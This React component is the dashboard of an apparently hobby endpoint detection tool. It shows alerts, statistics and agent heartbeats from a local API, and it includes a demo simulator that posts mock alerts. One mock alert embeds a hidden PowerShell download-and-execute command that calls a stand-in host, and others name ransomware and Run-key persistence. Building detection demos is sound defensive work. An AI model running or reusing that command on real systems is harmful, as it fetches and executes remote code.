import React, { useState, useEffect, useRef } from 'react';
import { AlertOctagon, ShieldAlert, Wifi, Clock, Terminal, Calendar, SlidersHorizontal, Eye, Play, Sparkles } from 'lucide-react';

const API_BASE = "http://127.0.0.1:5000/api";

export default function Dashboard({ onSelectAlert }) {
  const [alerts, setAlerts] = useState([]);
  const [stats, setStats] = useState({ total_alerts: 0, severities: { LOW: 0, MEDIUM: 0, HIGH: 0, CRITICAL: 0 }, online_agents: 0 });
  const [systemStatus, setSystemStatus] = useState([]);
  
  // Filters
  const [severityFilter, setSeverityFilter] = useState('');
  const [hostFilter, setHostFilter] = useState('');
  const [dateFilter, setDateFilter] = useState('');
  
  // UI states
  const [isBackendOffline, setIsBackendOffline] = useState(false);
  const [flashingAlerts, setFlashingAlerts] = useState(new Set());
  const previousAlertIdsRef = useRef(new Set());

  // Simulation state
  const [isSimulating, setIsSimulating] = useState(false);

  const fetchDashboardData = async () => {
    try {
      // 1. Fetch Stats
      const statsRes = await fetch(`${API_BASE}/stats`);
      if (statsRes.ok) {
        const statsData = await statsRes.json();
        setStats(statsData);
      }

      // 2. Fetch Alerts
      let alertsUrl = `${API_BASE}/alerts`;
      const queryParams = [];
      if (severityFilter) queryParams.push(`severity=${severityFilter}`);
      if (hostFilter) queryParams.push(`host=${hostFilter}`);
      if (dateFilter) queryParams.push(`date=${dateFilter}`);
      if (queryParams.length > 0) {
        alertsUrl += `?${queryParams.join('&')}`;
      }
      
      const alertsRes = await fetch(alertsUrl);
      if (alertsRes.ok) {
        const alertsData = await alertsRes.json();
        
        // Check for new alerts to trigger flash animation
        if (previousAlertIdsRef.current.size > 0) {
          const currentIds = new Set(alertsData.map(a => a.id));
          const newIds = new Set();
          
          for (const alert of alertsData) {
            if (!previousAlertIdsRef.current.has(alert.id)) {
              newIds.add(alert.id);
            }
          }

          if (newIds.size > 0) {
            setFlashingAlerts(prev => {
              const updated = new Set(prev);
              newIds.forEach(id => updated.add(id));
              return updated;
            });

            // Clear flash after 3 seconds
            setTimeout(() => {
              setFlashingAlerts(prev => {
                const updated = new Set(prev);
                newIds.forEach(id => updated.delete(id));
                return updated;
              });
            }, 3000);
          }
          previousAlertIdsRef.current = currentIds;
        } else {
          // Initialize ref on first load
          previousAlertIdsRef.current = new Set(alertsData.map(a => a.id));
        }

        setAlerts(alertsData);
      }

      // 3. Fetch endpoints system status for heartbeat display
      const statusRes = await fetch(`${API_BASE}/system-status`);
      if (statusRes.ok) {
        const statusData = await statusRes.json();
        setSystemStatus(statusData);
      }

      setIsBackendOffline(false);
    } catch (err) {
      console.error("Failed to connect to backend:", err);
      setIsBackendOffline(true);
    }
  };

  // Poll for changes
  useEffect(() => {
    fetchDashboardData();
    const interval = setInterval(fetchDashboardData, 3000);
    return () => clearInterval(interval);
  }, [severityFilter, hostFilter, dateFilter]);

  // Trigger simulated alerts directly from the dashboard
  const triggerSimulation = async (type) => {
    setIsSimulating(true);
    let mockAlert = {};
    const mockHost = "SIMULATED-ENDPOINT";

    if (type === 'ransomware') {
      mockAlert = {
        severity: "CRITICAL",
        category: "ransomware_activity",
        description: "Simulated Ransomware Event: Rapid encryption of 14 files detected in temporary directory.",
        process_name: "cryptolocker_mock.exe",
        pid: 14820,
        mitre_technique: "T1486",
        host: mockHost,
        raw_data: {
          test_path: "C:\\Users\\madde\\OneDrive\\Desktop\\Ai Powered End-Point Detection Response\\agent\\test_watch_dir",
          files_modified: ["file1.txt.locked", "file2.jpg.locked", "file3.docx.locked", "file4.xlsx.locked", "file5.pdf.locked"]
        }
      };
    } else if (type === 'office_cmd') {
      mockAlert = {
        severity: "HIGH",
        category: "process_spawn",
        description: "Simulated Office Child Process: excel.exe spawned powershell.exe to download remote payload.",
        process_name: "powershell.exe",
        pid: 8904,
        mitre_technique: "T1059",
        host: mockHost,
        raw_data: {
          parent_pid: 2012,
          parent_name: "excel.exe",
          cmdline: ["powershell.exe", "-nop", "-w", "hidden", "-c", "IEX (New-Object Net.WebClient).DownloadString('http://badsite.com/payload')"]
        }
      };
    } else if (type === 'persistence') {
      mockAlert = {
        severity: "HIGH",
        category: "registry_persistence",
        description: "Simulated Run Key Persistence: New autorun path added to startup settings registry.",
        process_name: "winlogon_helper.exe",
        pid: 4120,
        mitre_technique: "T1547.001",
        host: mockHost,
        raw_data: {
          registry_path: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SentinelMock",
          value: "C:\\Users\\Temp\\updater.exe"
        }
      };
    } else if (type === 'malware_hash') {
      mockAlert = {
        severity: "CRITICAL",
        category: "malware_hash",
        description: "Simulated Malware Hash Match: Known Wannacry hash signature matched running process binary.",
        process_name: "wannacry_mock.exe",
        pid: 10440,
        mitre_technique: "T1204",
        host: mockHost,
        raw_data: {
          exe_path: "C:\\Users\\Downloads\\wannacry_mock.exe",
          sha256: "44d88612fe8383e36e84c17fa73f8a3d531553c6e5e8e89f81be782618e47605"
        }
      };
    }

    try {
      await fetch(`${API_BASE}/alerts`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(mockAlert)
      });
      // Also register heartbeat for simulated host
      await fetch(`${API_BASE}/heartbeat`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ host: mockHost })
      });
      fetchDashboardData();
    } catch (err) {
      console.error(err);
    } finally {
      setIsSimulating(false);
    }
  };

  const getSeverityBadgeColor = (sev) => {
    switch (sev) {
      case 'CRITICAL': return 'bg-red-500/10 text-red-400 border-red-500/30';
      case 'HIGH': return 'bg-orange-500/10 text-orange-400 border-orange-500/30';
      case 'MEDIUM': return 'bg-yellow-500/10 text-yellow-400 border-yellow-500/30';
      case 'LOW': return 'bg-slate-500/10 text-slate-400 border-slate-500/30';
      default: return 'bg-slate-500/10 text-slate-400 border-slate-500/30';
    }
  };

  const getSeverityIconColor = (sev) => {
    switch (sev) {
      case 'CRITICAL': return 'text-red-500';
      case 'HIGH': return 'text-orange-500';
      case 'MEDIUM': return 'text-yellow-500';
      case 'LOW': return 'text-slate-400';
      default: return 'text-slate-400';
    }
  };

  // Group threats for attack chain view (filtering alerts that are threat chains)
  const threatChains = alerts.filter(a => a.category === 'threat_chain');
  const recentHeartbeat = systemStatus.length > 0 ? systemStatus[0] : null;

  return (
    <div className="flex-1 p-8 overflow-y-auto bg-slate-950 text-slate-100 min-h-screen">
      {/* Top Banner Alert for offline backend */}
      {isBackendOffline && (
        <div className="mb-6 p-4 bg-red-950/40 border border-red-800 rounded-lg text-red-200 text-sm flex items-center space-x-2 animate-pulse">
          <AlertOctagon className="w-5 h-5" />
          <span><strong>Backend Offline:</strong> Unable to connect to Flask REST API server (http://127.0.0.1:5000). Please start the backend script.</span>
        </div>
      )}

      {/* Header Info */}
      <div className="flex justify-between items-center mb-8">
        <div>
          <h2 className="text-2xl font-bold tracking-tight text-slate-100 font-sans m-0">Security Operations Center</h2>
          <p className="text-slate-400 text-sm mt-1">Live endpoint threat detection feed & telemetry logs.</p>
        </div>

        {/* Demo Simulation Controls */}
        <div className="flex items-center space-x-3 bg-slate-900 border border-slate-800 p-2 rounded-lg">
          <div className="flex items-center space-x-1.5 px-2 text-indigo-400 text-xs font-mono">
            <Sparkles className="w-4 h-4" />
            <span>DEMO SIMULATOR:</span>
          </div>
          <button 
            disabled={isSimulating}
            onClick={() => triggerSimulation('office_cmd')}
            className="px-2.5 py-1.5 bg-slate-800 hover:bg-slate-700 disabled:opacity-50 text-xs rounded font-medium border border-slate-700 flex items-center space-x-1"
          >
            <Play className="w-3 h-3 text-emerald-400" />
            <span>Office Shell</span>
          </button>
          <button 
            disabled={isSimulating}
            onClick={() => triggerSimulation('persistence')}
            className="px-2.5 py-1.5 bg-slate-800 hover:bg-slate-700 disabled:opacity-50 text-xs rounded font-medium border border-slate-700 flex items-center space-x-1"
          >
            <Play className="w-3 h-3 text-emerald-400" />
            <span>Persistence</span>
          </button>
          <button 
            disabled={isSimulating}
            onClick={() => triggerSimulation('ransomware')}
            className="px-2.5 py-1.5 bg-slate-800 hover:bg-slate-700 disabled:opacity-50 text-xs rounded font-medium border border-slate-700 flex items-center space-x-1"
          >
            <Play className="w-3 h-3 text-red-400" />
            <span>Ransomware</span>
          </button>
          <button 
            disabled={isSimulating}
            onClick={() => triggerSimulation('malware_hash')}
            className="px-2.5 py-1.5 bg-slate-800 hover:bg-slate-700 disabled:opacity-50 text-xs rounded font-medium border border-slate-700 flex items-center space-x-1"
          >
            <Play className="w-3 h-3 text-red-400" />
            <span>Malware Hash</span>
          </button>
        </div>
      </div>

      {/* Stats Cards Grid */}
      <div className="grid grid-cols-1 md:grid-cols-4 gap-6 mb-8">
        <div className="bg-slate-900 border border-slate-800/80 p-6 rounded-xl flex items-center justify-between shadow-xl">
          <div>
            <span className="text-slate-400 text-xs font-mono uppercase tracking-wider block">Total Alerts</span>
            <span className="text-3xl font-extrabold text-slate-100 font-mono mt-2 block">{stats.total_alerts}</span>
          </div>
          <div className="bg-slate-800 p-3 rounded-lg border border-slate-700">
            <ShieldAlert className="w-6 h-6 text-indigo-400" />
          </div>
        </div>

        <div className="bg-slate-900 border border-slate-800/80 p-6 rounded-xl flex items-center justify-between shadow-xl">
          <div>
            <span className="text-slate-400 text-xs font-mono uppercase tracking-wider block font-semibold">Critical Threats</span>
            <span className="text-3xl font-extrabold text-red-500 font-mono mt-2 block">{stats.severities.CRITICAL}</span>
          </div>
          <div className="bg-red-950/20 p-3 rounded-lg border border-red-500/20">
            <AlertOctagon className="w-6 h-6 text-red-500 animate-pulse" />
          </div>
        </div>

        <div className="bg-slate-900 border border-slate-800/80 p-6 rounded-xl flex items-center justify-between shadow-xl">
          <div>
            <span className="text-slate-400 text-xs font-mono uppercase tracking-wider block">Active Agents</span>
            <span className="text-3xl font-extrabold text-emerald-400 font-mono mt-2 block">{stats.online_agents}</span>
          </div>
          <div className="bg-emerald-950/20 p-3 rounded-lg border border-emerald-500/20">
            <Wifi className="w-6 h-6 text-emerald-400" />
          </div>
        </div>

        <div className="bg-slate-900 border border-slate-800/80 p-6 rounded-xl flex items-center justify-between shadow-xl">
          <div>
            <span className="text-slate-400 text-xs font-mono uppercase tracking-wider block">Last Heartbeat</span>
            <span className="text-sm font-semibold text-slate-200 mt-3 block font-mono">
              {recentHeartbeat ? `${recentHeartbeat.host} (${recentHeartbeat.status})` : 'No Agents'}
            </span>
          </div>
          <div className="bg-slate-800 p-3 rounded-lg border border-slate-700">
            <Clock className="w-6 h-6 text-slate-400" />
          </div>
        </div>
      </div>

      {/* Main Content: Left Alerts Feed, Right Attack Chains */}
      <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
        
        {/* Left Side: Alerts Feed */}
        <div className="lg:col-span-2 space-y-6">
          <div className="bg-slate-900 border border-slate-800/80 rounded-xl shadow-2xl p-6">
            
            {/* Filters Bar */}
            <div className="flex flex-col md:flex-row md:items-center justify-between pb-6 border-b border-slate-800 mb-6 gap-4">
              <h3 className="text-lg font-bold font-sans flex items-center space-x-2 m-0 text-slate-100">
                <Terminal className="w-5 h-5 text-indigo-400" />
                <span>Detection Alerts Feed</span>
              </h3>

              <div className="flex flex-wrap items-center gap-3">
                {/* Severity Filter */}
                <div className="flex items-center space-x-1.5">
                  <SlidersHorizontal className="w-4 h-4 text-slate-500" />
                  <select 
                    value={severityFilter}
                    onChange={(e) => setSeverityFilter(e.target.value)}
                    className="bg-slate-950 border border-slate-850 text-slate-300 text-xs rounded px-2.5 py-1.5 focus:outline-none focus:border-indigo-500"
                  >
                    <option value="">All Severities</option>
                    <option value="CRITICAL">CRITICAL</option>
                    <option value="HIGH">HIGH</option>
                    <option value="MEDIUM">MEDIUM</option>
                    <option value="LOW">LOW</option>
                  </select>
                </div>

                {/* Host Filter */}
                <input 
                  type="text" 
                  placeholder="Filter Host..."
                  value={hostFilter}
                  onChange={(e) => setHostFilter(e.target.value)}
                  className="bg-slate-950 border border-slate-850 text-slate-300 text-xs rounded px-2.5 py-1.5 focus:outline-none focus:border-indigo-500 w-28"
                />

                {/* Date Filter */}
                <div className="flex items-center space-x-1">
                  <Calendar className="w-4 h-4 text-slate-500" />
                  <input 
                    type="date"
                    value={dateFilter}
                    onChange={(e) => setDateFilter(e.target.value)}
                    className="bg-slate-950 border border-slate-850 text-slate-300 text-xs rounded px-2 py-1 focus:outline-none focus:border-indigo-500"
                  />
                </div>
              </div>
            </div>

            {/* Alerts List */}
            <div className="space-y-4 max-h-[600px] overflow-y-auto pr-2">
              {alerts.length === 0 ? (
                <div className="text-center py-12 text-slate-500 font-mono text-sm border border-dashed border-slate-800 rounded-lg">
                  No detection events logged matching current filters.
                </div>
              ) : (
                alerts.map((alert) => {
                  const isFlashing = flashingAlerts.has(alert.id);
                  const isChain = alert.category === 'threat_chain';

                  return (
                    <div 
                      key={alert.id}
                      className={`p-4 border rounded-lg transition-all duration-300 hover:border-slate-700 bg-slate-950/40 relative overflow-hidden flex flex-col justify-between ${
                        isFlashing 
                          ? 'border-yellow-500 shadow-[0_0_15px_rgba(234,179,8,0.2)] animate-pulse'
                          : isChain 
                          ? 'border-red-500/40 bg-red-950/10'
                          : 'border-slate-800'
                      }`}
                    >
                      <div className="flex items-start justify-between">
                        <div>
                          <div className="flex items-center space-x-2 flex-wrap gap-y-1">
                            {/* Severity Tag */}
                            <span className={`text-[10px] font-mono font-bold px-2 py-0.5 rounded border ${getSeverityBadgeColor(alert.severity)}`}>
                              {alert.severity}
                            </span>
                            
                            {/* Category Title */}
                            <span className="text-xs text-indigo-400 font-mono tracking-wide">
                              [{alert.category.replace('_', ' ').toUpperCase()}]
                            </span>

                            {/* MITRE Technique */}
                            {alert.mitre_technique && (
                              <span className="text-[10px] font-mono bg-slate-900 border border-slate-800 text-slate-400 px-1.5 py-0.5 rounded">
                                MITRE {alert.mitre_technique}
                              </span>
                            )}

                            {/* Process Info */}
                            {alert.process_name && (
                              <span className="text-xs text-slate-400 font-mono bg-slate-900/60 px-2 py-0.5 rounded">
                                {alert.process_name} (PID: {alert.pid})
                              </span>
                            )}
                          </div>

                          <p className="text-sm font-medium text-slate-200 mt-2.5 leading-snug">
                            {alert.description}
                          </p>
                        </div>

                        {/* View Button */}
                        <button
                          onClick={() => onSelectAlert(alert.id)}
                          className="p-1.5 hover:bg-slate-800 rounded text-slate-400 hover:text-slate-100 border border-transparent hover:border-slate-700 transition"
                          title="View Details"
                        >
                          <Eye className="w-4 h-4" />
                        </button>
                      </div>

                      {/* Footer Details */}
                      <div className="flex justify-between items-center text-[10px] text-slate-500 font-mono border-t border-slate-900 pt-2.5 mt-3">
                        <span>HOST: <strong className="text-slate-400">{alert.host}</strong></span>
                        <span>{alert.timestamp}</span>
                      </div>
                    </div>
                  );
                })
              )}
            </div>

          </div>
        </div>

        {/* Right Side: Attack Chain Timeline */}
        <div className="space-y-6">
          <div className="bg-slate-900 border border-slate-800/80 rounded-xl shadow-2xl p-6">
            <h3 className="text-lg font-bold font-sans flex items-center space-x-2 pb-4 border-b border-slate-800 mb-6 m-0 text-slate-100">
              <ShieldAlert className="w-5 h-5 text-red-400" />
              <span>Attack Chain Timeline</span>
            </h3>

            {threatChains.length === 0 ? (
              <div className="text-center py-12 text-slate-500 font-mono text-xs border border-dashed border-slate-800 rounded-lg">
                No correlated threat chains identified yet. The correlation engine evaluates multiple alerts per process/host in 60s windows.
              </div>
            ) : (
              <div className="relative border-l border-slate-800 pl-4 ml-2 space-y-8">
                {threatChains.map((chain) => (
                  <div key={chain.id} className="relative group">
                    {/* Glowing Bullet icon */}
                    <div className="absolute -left-[25px] mt-1.5 w-4 h-4 rounded-full bg-red-600 border-2 border-slate-900 shadow-[0_0_8px_rgba(220,38,38,0.7)] z-10 animate-ping" />
                    <div className="absolute -left-[25px] mt-1.5 w-4 h-4 rounded-full bg-red-600 border-2 border-slate-900 shadow-[0_0_8px_rgba(220,38,38,0.7)] z-10" />

                    <div>
                      <div className="flex items-center justify-between text-xs text-slate-500 font-mono mb-1">
                        <span className="text-red-400 font-bold uppercase">CHAIN ALERT</span>
                        <span>{chain.timestamp}</span>
                      </div>

                      <h4 className="text-sm font-bold text-slate-200 m-0 group-hover:text-indigo-400 transition">
                        Correlated Detection on {chain.host}
                      </h4>
                      <p className="text-xs text-slate-400 mt-2 leading-normal bg-slate-950 p-2.5 rounded border border-red-900/30">
                        {chain.description}
                      </p>

                      <button
                        onClick={() => onSelectAlert(chain.id)}
                        className="text-[11px] text-indigo-400 hover:text-indigo-300 font-mono mt-2 underline flex items-center space-x-1"
                      >
                        <span>Analyze chain logs</span>
                        <span>&rarr;</span>
                      </button>
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>
        </div>

      </div>
    </div>
  );
}
